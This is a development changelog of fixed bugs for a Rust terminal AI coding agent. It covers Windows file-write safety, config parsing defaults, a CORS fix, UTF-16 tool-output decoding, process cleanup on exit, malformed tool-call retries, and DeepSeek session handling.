- ✅ **2026-08-26 clippy pass (#15)** — `[lints.clippy]` added with `redundant_clone = "deny"` (`deny`, not `warn`: a specific level outranks `-D warnings`, as the `[lints.rust]` comment already documents; verified with a probe — reintroducing one clone fails the build with exit 101). Nine redundant clones removed (`app/keys/mcp.rs` ×2, `app/keys/onboarding.rs`, `app/providers.rs`, `commands/defs/cwd.rs`, `commands/defs/import.rs`, `server/openai.rs`, `tools/registry.rs`, `tui/render/mcp.rs`). Two corrections to the review: the `perf` group (and `large_enum_variant` inside it) is **already on by clippy's default** and clean, so there was nothing to add; `needless_collect` was **rejected** — all three hits are false, `collect()` there deliberately ends a borrow before a mutation or an `.await` (`mcp/manager.rs` documents exactly that in six lines). `#[allow]` → `#[expect]`: 10 attributes plus one module-level `#![allow]` the review's grep missed; one survives on purpose (`app/events.rs`, where `expect` would be unfulfilled under `cargo test` — stated in the code), and one dead attribute was deleted rather than converted (`app/system_prompt.rs::build` has exactly 7 args, below the lint's threshold). `→ Cargo.toml`, 10 source files

- ✅ **2026-08-26 review fix batch** — full-codebase review `.docs/review-2026-08-26-rust.md` (20 numbered findings), 6 closed same day:
  - **#1 (Critical) — `atomic_write` could lose data entirely on Windows, not just truncate it.** The `#[cfg(windows)]` remove-before-rename block claimed `std::fs::rename` fails when the target exists on Windows — false, `MoveFileExW`/`MOVEFILE_REPLACE_EXISTING` already replaces; the remove opened a window where a crash left no file at all. Also folds in **#12 (Medium)**: `File::sync_all()` before the rename, and a unique temp name (pid + `AtomicU64`) so concurrent writers to one path can't share a temp file. `→ src/util.rs` (`atomic_write`); consequence in `src/app/persist.rs`'s module doc, which no longer cites the fixed `.tmp` path.
  - **#2 (Critical) — a config.toml missing one section/key failed to parse and the TUI silently fell back to full defaults for the whole run.** `provider`/`ui`/`agent`/`mcp` got `#[serde(default)]` on `Config`; every scalar field of `ProviderConfig`/`UiConfig`/`AgentConfig` got `#[serde(default = "named_fn")]` (named functions, not bare `#[serde(default)]` — that would zero/false the real defaults). `Config` now derives `Default`. No `deny_unknown_fields`. `→ src/config/mod.rs`
  - **#5 (High) — CORS headers went out on every `/serve` response regardless of whether auth was configured**, while the bearer check only engages when `api_key` is set — any open web page could cross-origin read a loopback reply with no key configured. Now gated on `context.api_key.is_some()`. `→ src/server/http.rs`
  - **#11 (Medium) — bare `String::from_utf8_lossy` on child output inside the harness itself**, violating invariant 4 in code written after the invariant. Replaced with `util::decode_process_output`. `→ src/harness/scenario.rs`
  - **#16 (Low) — `sandbox/config.template.toml` advertised three `[ui]` keys removed from `UiConfig` in the 2026-07-15 sweepables pass.** Dropped. `→ sandbox/config.template.toml`
  - Plus, outside the review, **Stage 0 of `.docs/vision-local-image-understanding.md`**: `/attach`'s `submit_input` used `read_to_string(...).ok()?` inside a `filter_map`, so a non-UTF-8 file (e.g. a PNG) vanished entirely — status bar said "1 file attached", model got nothing. Moved to a pure `build_attachment_section` helper that always names the file and always emits a block (placeholder text for unreadable content, the OS error for an open failure). `→ src/app/keys/chat.rs` (`build_attachment_section`)
  - Tests 493→504 passing (508 total, 4 `#[ignore]`d), clippy 0, fmt clean. The other 14 findings are open — see CRITICAL/HIGH/MEDIUM/LOW above (prefixed `review-2026-08-26 #N`) and `.docs/review-2026-08-26-rust.md`. Full write-up: `JOURNAL/2026-08-26.md`.

- ✅ **Tool output in UTF-16 was decoded as UTF-8, handing the model mojibake instead of the error** (found 2026-08-25 by `harness mine` on its first trace corpus; fixed same day). On Windows `bash` commonly resolves to WSL, and `wsl.exe` writes *its own* diagnostics in UTF-16LE — a failed ext4.vhdx mount arrived as `1d 04 35 04 20 00 43 04 34 04`, unreadable to model and human alike. New shared `util::decode_process_output`: BOM first, then endianness inferred from which side of each byte pair carries a byte that cannot occur in text (< 0x20 excluding tab/CR/LF, or 0x7F). Counting NULs is not enough — `Н` (U+041D) is `1D 04`, so a Russian message has none; the first attempt at this heuristic failed its own test for exactly that reason. Both streaming readers now keep **raw bytes** (as their doc comments always claimed) instead of decoding per line and re-encoding — a UTF-16 newline is `0A 00`, so `read_until(b'
')` yields half-aligned chunks that cannot be decoded in isolation; one decode of the finished buffer replaces four scattered `from_utf8_lossy` calls. `→ src/util.rs` (`decode_process_output`), `src/tools/shell.rs` (`capped_pipe_reader` + collection site), `src/tools/background/spawn.rs`, `src/tools/background/types.rs` (`sanitize_terminal_output`)

- ✅ **Harness contaminated the workspace it was measuring** (found 2026-08-25 on the first tool-using run). `driver::exec` changed the process working directory into the scenario's workspace *before* resolving a relative `--trace` path, so the trace and its parent directories were created **inside the directory under test** — the agent then listed the harness's own scratch folder as part of the workspace. Trace paths are now absolutised before the `chdir`. `→ src/harness/driver.rs` (`absolutize`)

- ✅ **Quitting during the background MCP/semantic load left the process alive, holding the shell** (user-reported 2026-07-15, evening). Two compounding waits on exit: (1) `run()`'s `self.mcp.lock().await.shutdown_all().await` was the only unbounded cleanup step — now under the same 3s timeout as its neighbors (on timeout, children die with the process via the Windows kill-on-close Job Object / `kill_on_drop`); (2) the real killer — `#[tokio::main]`'s implicit runtime drop **waits for all `spawn_blocking` tasks**, and the semantic layer legitimately runs ONNX embedding there for seconds-to-minutes (model init/download, MCP-corpus re-embed, history backfill) — blocking work can't be aborted. `main` now builds the runtime manually and calls `shutdown_timeout(2s)` after `run_async` returns: abandoning the blocking threads is safe (persister already flushed bounded, every durable write is `atomic_write`, the semantic index is a rebuildable cache). Side effect worth knowing: a hung old instance used to keep its half-started `npx` MCP children alive, which could then collide with a relaunched instance's copies of the same servers (npm cache/port contention) — the "MCP acting up after a bad exit" symptom. `→ src/main.rs`, `src/app/mod.rs` (`run`)

- ✅ **2026-07-15 sweepables pass** — `write_history` now logs serialize/write failures; the skills toggle no longer reloads config from disk (a fresh-copy save used to silently clobber unsaved in-memory config changes); `/import`'s id-truncate is char-boundary-defensive; dead `cursor_pos` and the three never-read UiConfig fields deleted. `→ src/session.rs`, `src/app/pickers.rs`, `src/app/keys/modal.rs`, `src/commands/defs/import.rs`, `src/tui/widgets/input.rs`, `src/config/mod.rs`

- ✅ **2026-07-15 defect batch** — same-day fixes for the quality audit's defect findings (tests 434→436, clippy 0, fmt clean):
  - **MCP stdio children now bound to the Windows kill-on-close Job Object** (`win_job` re-exported from `tools/background`, assigned in `StdioTransport::new`) — a force-close can no longer orphan `npx …server-*` children. `→ src/mcp/transport.rs`, `src/tools/background/mod.rs`
  - **MCP view `'d'` (remove server) spawned off the event loop** and reports via `McpOperationDone`, matching toggle/reconnect — the manager lock is no longer held across process-close + config-write on the loop. `→ src/app/keys/mcp.rs`
  - **`tick_is_visual` unified**: checks the *focused* conversation only, and the `Tick` arm reuses the same predicate — a background sidechat no longer forces a full redraw every ~120 ms. `→ src/app/mod.rs`
  - **Sub-agents got the malformed-tool-call recovery**: `parse_tool_calls_with_errors` + the main loop's bounded retry (shared `MAX_MALFORMED_TOOL_RETRIES`/`malformed_tool_feedback`, now `pub(crate)` in runner.rs); exhausted retries return an explicit `Err` instead of a silent empty answer; `parse_tool_calls` demoted to a `#[cfg(test)]` helper. Regression test: `malformed_tool_call_is_retried_not_swallowed`. `→ src/agent/sub_agent.rs`, `src/agent/runner.rs`, `src/agent/tool_parser.rs`
  - **Semantic layer poison-tolerant**: new `lock_inner()` (`PoisonError::into_inner`) replaces every bare `.lock().unwrap()` on blocking paths; bounded event-loop paths keep treating poison as "busy, degrade". (Embedding still runs under the lock — hold-time only, degrade paths cover it.) Test: `poisoned_lock_recovers_instead_of_panicking`. `→ src/semantic/mod.rs`
  - **Server stats**: requests counted before the auth gate, so 401s can't push `errors > requests`. `→ src/server/http.rs`
  - **`/export` writes through `util::atomic_write`**. `→ src/commands/defs/export.rs`

- ✅ `~~Theme is hardcoded Catppuccin Mocha; `ui.theme` config is ignored~~` — fixed 2026-07-05 with the multi-theme system (`Theme::resolve(&config.ui)`, 10 presets, `/themes`, custom themes). Entry was stale in LOW until 2026-07-15.

- ✅ **Semantic hint silently displaced the user's message on the DeepSeek wire** (2026-07-13). `run_agent_loop` pushed the RAG hint as a `Role::System` message **after** the newest user message; `split_system_prompt` only extracts the *first* system message, and `build_prompt` on a continuing session sent **only `messages.last()`** — so whenever the hint fired, the request became `### USER INPUT\n[Hint…]` and the user's actual text never reached the server (on the first send it was mislabeled into `### LOCAL MEMORY` while the hint posed as USER INPUT). Symptom: model "hallucinating"/answering off-target exactly when semantic matching worked. **Fix:** (1) hint now inserted *before* the user message (`runner.rs` `rposition`+`insert`); (2) `build_prompt` rewritten around a **tail batch** — everything after the last assistant message goes out, each piece as its own section (`### NOTE` for system notes, `### USER INPUT`, `### TOOL RESULT: …`), so a user message can never be displaced regardless of ordering; (3) `should_reset` in `stream.rs` now uses role-aware `is_first_conversational_send` (a hint no longer masks a fresh conversation); (4) every non-empty send gets a trailing one-line `FORMAT_REMINDER` (recency anchor for the tool-call format). Regression tests: `hint_before_user_keeps_user_input_last`, `trailing_system_note_never_displaces_user_input`, `first_send_renders_hint_as_note_not_memory`. `→ src/provider/prompt.rs`, `src/provider/deepseek/stream.rs`, `src/agent/runner.rs`. Write-up: `JOURNAL/2026-07-13.md`.

- ✅ **Frozen agent on malformed `<tool_use>` + orphaned detached powershell** (2026-07-07). DeepSeek emitted a `<tool_use>` with swapped `</tool_use>`/`</arguments>` closing tags **and** invalid JSON (unescaped quotes around a Windows path). `parse_tool_calls` silently dropped it (log-only warn), `strip_tool_calls` erased it → empty turn → `AgentDone` with nothing shown/run; every later turn repeated → "frozen". The same unbalanced quote hung `powershell -Command` (unterminated string, `stdin=null`, `DETACHED_PROCESS`), and detached jobs are only reaped on graceful exit → a force-close orphaned 6 of them. **Fix:** (1) `parse_tool_calls_with_errors` + tolerant `extract_arguments` (swapped tags, dropped `<arguments>`, `{"name","arguments"}` shape) — broken JSON becomes a diagnostic, never a guessed call; (2) runner feeds the parse error back and retries (`MAX_MALFORMED_TOOL_RETRIES=2`) instead of ending silently; (3) Windows Job Object with `KILL_ON_JOB_CLOSE` binds every background/PTY child so a force-close kills the tree. `→ src/agent/tool_parser.rs`, `src/agent/runner.rs`, `src/tools/background/types.rs` (`win_job`) + `spawn.rs`. Write-up: `JOURNAL/2026-07-07.md` (pt.2).

- ✅ `~~ONNX embedder OOM on low-RAM hosts: `bad allocation` / `BFCArena Failed to allocate ~1.2 GB` on `/encoder/layer.0/attention/self/Add`~~` — `Embedder::embed(_, None)` let fastembed use its default batch of **256**; peak attention memory ≈ `batch × 12 heads × 512² × 4B` ≈ 3.2 GB, which OOMs on thin machines (surfaced during `backfill_history`, the heaviest embed pass). seq is already truncated to 512 and history already chunked, so batch was the only unbounded lever. Fixed 2026-07-06: new `[semantic] rag_limit` (`auto`/`off`/`<N>`) + `/rag-limit` command; **auto** sizes the batch from total RAM (`util::total_ram_bytes()`, per-platform, falls back to batch 8 when RAM can't be probed). e5-small is non-quantized so an arbitrary cap is safe. `→ src/semantic/embedder.rs`, `src/config/mod.rs`, `src/util.rs`, `src/commands/defs/rag_limit.rs`. Full write-up: `JOURNAL/2026-07-06.md` (pt.2).

- ✅ `~~Long chat lines (e.g. a markdown table) climb a few columns onto the right stats panel~~` — two compounding bugs: (1) `tui/render/mod.rs` reserved the panel column as `34.min(width/4)` while `widgets::panel` always draws a fixed 34, so on terminals < ~136 cols the chat `Rect` overlapped the panel and wrapped its text too wide; (2) the panel painted its background via `Block`/`Paragraph` *styles*, which only recolor cells and don't clear the glyphs already there, so overlapping chat text bled through the panel's blank/indented cells. Fixed 2026-07-06 (Session 5): `panel::panel_width()` = exact drawn width, reserved by the layout with a 1-col separator gap; `Clear` widget over `panel_area` before the bg fill; panel auto-collapses to the plain layout on very narrow terminals. `→ src/tui/render/mod.rs`, `src/tui/widgets/panel.rs`

- ✅ `~~Loading an existing local session (/sessions → /load) and sending a message silently created a brand-new DeepSeek remote session, even though the old one was still live~~` — root cause: the DeepSeek-side `SessionState` (`session_id`/`parent_message_id`) was never persisted anywhere, and `handle_load_session` unconditionally called `provider.reset()` on every local-session load, discarding any in-memory identity too. So *any* app restart, or any `/load`, always started a fresh remote `chat_session` with no way to tell. Fixed 2026-07-04: `Session` now persists `provider_session_id`/`provider_parent_message_id`/`broken`; `LLMProvider` gained `session_identity`/`session_is_alive`/`adopt_session`; `/load` checks aliveness off-loop and either resumes the same remote thread (`adopt_session`) or marks the session `broken` (yellow ⚠ in `/sessions`, cleared again once a fresh remote link is confirmed) and replays full local history as one prompt on the next message. Side-fix: `auto_save_session` previously wiped a session's `tag` back to `None` on every turn after a `/load`/`/import` (only ever wrote `tag: None` regardless of the file's actual tag) — now mirrored on `Conversation` and round-tripped correctly. Full flow in `reference/CONFIG.md` → "Remote session resume". `→ src/session.rs`, `src/provider/mod.rs`, `src/provider/deepseek/mod.rs`, `src/app/mod.rs`
- ✅ `~~PowerShell commands with genuinely empty output (e.g. a filter matching nothing) were reported to the agent as "[powershell exited successfully but returned no stdout/stderr; output capture likely failed]" — a ToolResult::error~~` — the 2026-07-03 evening pass added this as a speculative capture-failure guard, but exit-0 + empty stdout/stderr is a normal, common outcome (no matches, silent success like `Set-Content`), not evidence of a bug. The agent read the `is_error` flag and treated a healthy zero-result command as broken. Fixed 2026-07-04: same branch now returns `ToolResult::success("(command completed successfully with no output)")`; the `shell.foreground.empty_success` debug-log event is unchanged for diagnostics if a real capture bug ever surfaces. `→ src/tools/shell.rs`
- ✅ `~~Every turn ends with "stream ended early…" warning; final answers abort as AgentError~~` — the strict-stop pass wrongly assumed DeepSeek ends its SSE with `data: [DONE]`; the live protocol just closes the connection (0 `[DONE]` in a full session log). Clean EOF is now a normal stop in both `complete`/`complete_stream`; explicit finish signals (`[DONE]` ±space, `FINISHED` status patch, terminal BATCH) recognized in `process_stream_line`; unrecognized SSE lines now logged (`completion.*.skipped`). Fixed 2026-07-03 evening — see `JOURNAL/2026-07-03.md`. Watch item: one zero-content stream (metadata only, instant close) remains unexplained; skipped-line logging will identify it if it recurs.

- ✅ **2026-07-03 follow-ups** — ephemeral remote-session leak fixed: `LLMProvider::discard_remote_session` wired into sidechat/sub-agent finalize, stop, foreground `task` forks, and (bounded, 3s) app exit; user-facing `/delete [id]` + `/delete-local [id]` added (shared multi-select picker, All/Local/Remote filter = deletion scope, confirm step, background remote fetch/delete via `RemoteSessionsListed`/`SessionsDeleted` events); `deepseek.rs` split into `deepseek/{mod,http,session,stream,endpoints}.rs`; deps bumped (reqwest 0.13, ratatui 0.30, crossterm 0.29, pulldown-cmark 0.13, toml 1.x); PoW wasm embedded via `include_bytes!`.

- ✅ **2026-07-02 refactor session** — see `reference/AUDIT-2026-07-02.md` for full detail; `JOURNAL/2026-07-02.md` for the session narrative. One line per subsystem:
  - **Streaming**: `complete_stream` now spawned as a task so the 120s idle guard races the live network call; reqwest client got `connect_timeout(10s)`/`read_timeout(120s)`; stray `gzip` header removed; `SseLineBuffer` rewritten byte-based with a 4MiB cap (was unbounded + O(n²)).
  - **MCP**: lock-free `client_for` handles replace holding `MCPManager`'s mutex across network `.await`s; stdio stderr now drained; JSON-RPC `id` correlation replaces order-assumed matching; `Transport::close()` now has real call sites (toggle/remove/reload/app-exit `shutdown_all`); `connect_all` now concurrent; honest connection-failure status; `persist_config` no longer copies foreign servers' secrets.
  - **GOAL**: evaluator moved off the event loop via `spawn_goal_evaluation` → `GoalEvaluationDone`; dead duplicate inline path and unused `GoalCycleFinished` variant removed; stale-verdict guard added.
  - **Commands/ACP**: `/goal` leading-slash registration bug fixed (+ round-trip test); `--acp` nested-runtime panic fixed with `block_in_place`.
  - **Render**: `run_loop` drains ≤256 events then renders once behind a dirty flag (idle = zero draws); per-message markdown/syntect cache in `tui/widgets/chat.rs`; token-estimate caching.
  - **Interaction/approval**: single-slot approval waiter replaced by a `PendingInteraction` queue; Esc/Ctrl+C now cancels wedged turns; `whitelist::persist_approval` makes "always allow" survive restarts.
  - **Conversation model**: `ChatMessage.ui_only` splits model-visible history from UI chrome; unified reducer methods (`begin_assistant_message`/`append_chunk`/`discard_empty_assistant`/`finish_turn`) replace the diverged focused/background duplicate logic; `send_to_agent` → `send_focused_turn(Option<ChatMessage>)` whose argument now actually reaches the model.
  - **Shell/background**: foreground shell got a 300s timeout + 1MiB cap + kill_on_drop + tree-kill; PowerShell UTF-8 prefix fixes cp866 mojibake; background readers survive non-UTF8; Unix process-group kill; async `force_kill_pid`; overflow flag no longer sticky.
  - **Persistence**: `util::atomic_write` wired into config/session/whitelist/mcp-config saves (was unused, zero call sites); session version checked on load; config file 0600 on Unix.
  - **Misc**: `/help` generated from the command registry; `@file` mention range clamp; skills frontmatter keeps repeated keys; markdown bold/italic/strikethrough now actually styled; MCP panel gap underflow fixed; scroll row-count uses ratatui's real line-count; stats-panel/landing-session disk reads cached; retry backoff made `saturating`.
  - **Dead code removed**: `parse_sse_event`/`ParsedSSEEvent` family, ~12 dead structs/consts in `provider/types.rs`, `AppState.error`, `GoalCycleFinished`, `CommandResult::NeedsAgent`, unused theme fields, `BackgroundHandle.id`, `SpawnOutcome.status/interactive`, `API_BASE`.
  - **Result**: clippy ~220→0 warnings, tests 84→189, CI added (`.github/workflows/ci.yml`).
- ✅ `~~Messages "evaporate" — appear in the TUI but never reach DeepSeek / the web view~~` — `parent_message_id` desync forked the session onto an invisible branch (triggered by interrupted/errored streams). Fixed by incremental persist + flush-on-error (`deepseek.rs`, commit `183712e`); structurally prevented by per-conversation `fork()` isolation.
- ✅ `~~GOAL pipeline wedges on empty prompt/goal, interrupt+new message~~` — overhaul `c0d4280`.
- ✅ `~~GOAL cycle has no max-iteration cap~~` — was fixed by the goal overhaul; BUGS.md had gone stale. `MAX_GOAL_ITERATIONS = 10` (`src/app/goal.rs`); `apply_verdict` gives up at the cap (test `gives_up_at_iteration_cap`).
- `~~No .gitignore entry for .memories/JOURNAL/~~` — JOURNAL is intentionally tracked in git.
